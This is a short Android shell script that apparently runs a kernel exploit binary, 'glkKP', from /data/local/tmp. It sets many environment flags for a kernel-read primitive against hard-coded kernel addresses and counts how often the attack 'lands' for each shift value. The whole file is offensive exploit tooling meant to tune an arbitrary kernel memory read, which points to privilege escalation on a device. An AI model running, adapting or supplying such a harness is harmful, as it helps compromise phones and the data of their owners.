#!/system/bin/sh
# Single kread-style write with a chosen shift; one line per run so the landing
# rate per shift can be counted from the logs.
#   $1 = tag  $2 = shift  $3 = value (= target address to read)
cd /data/local/tmp || exit 1
TAG=${1:-r0}
SH=${2:-4}
V=${3:-ffffff8003774ec0}
env GLK_L5=1 GLK_L5_ORACLE=$V GLK_L5_ORACLE_T=ffffff8003bde5f0 \
    GLK_SIGKICK=1 GLK_SHIFT=$SH \
    GLK_CLEAN=1 GLK_OWNER_ZERO=1 GLK_RELEASE_PIPE=1 GLK_FAKE_TOP=1 \
    GLK_ONE_CALL=1 GLK_NO_FALLBACK=1 GLK_TASK_OWNER=1 GLK_ONE_SHOT=1 \
    GLK_ARM_CHILD=1 \
    timeout 300 ./glkKP --load-prebuilt-profile ./profile.bin > /data/local/tmp/rt_$TAG.log 2>&1
ok=$(grep -c 'success=1' /data/local/tmp/rt_$TAG.log)
echo "tag=$TAG shift=$SH landed=$ok"
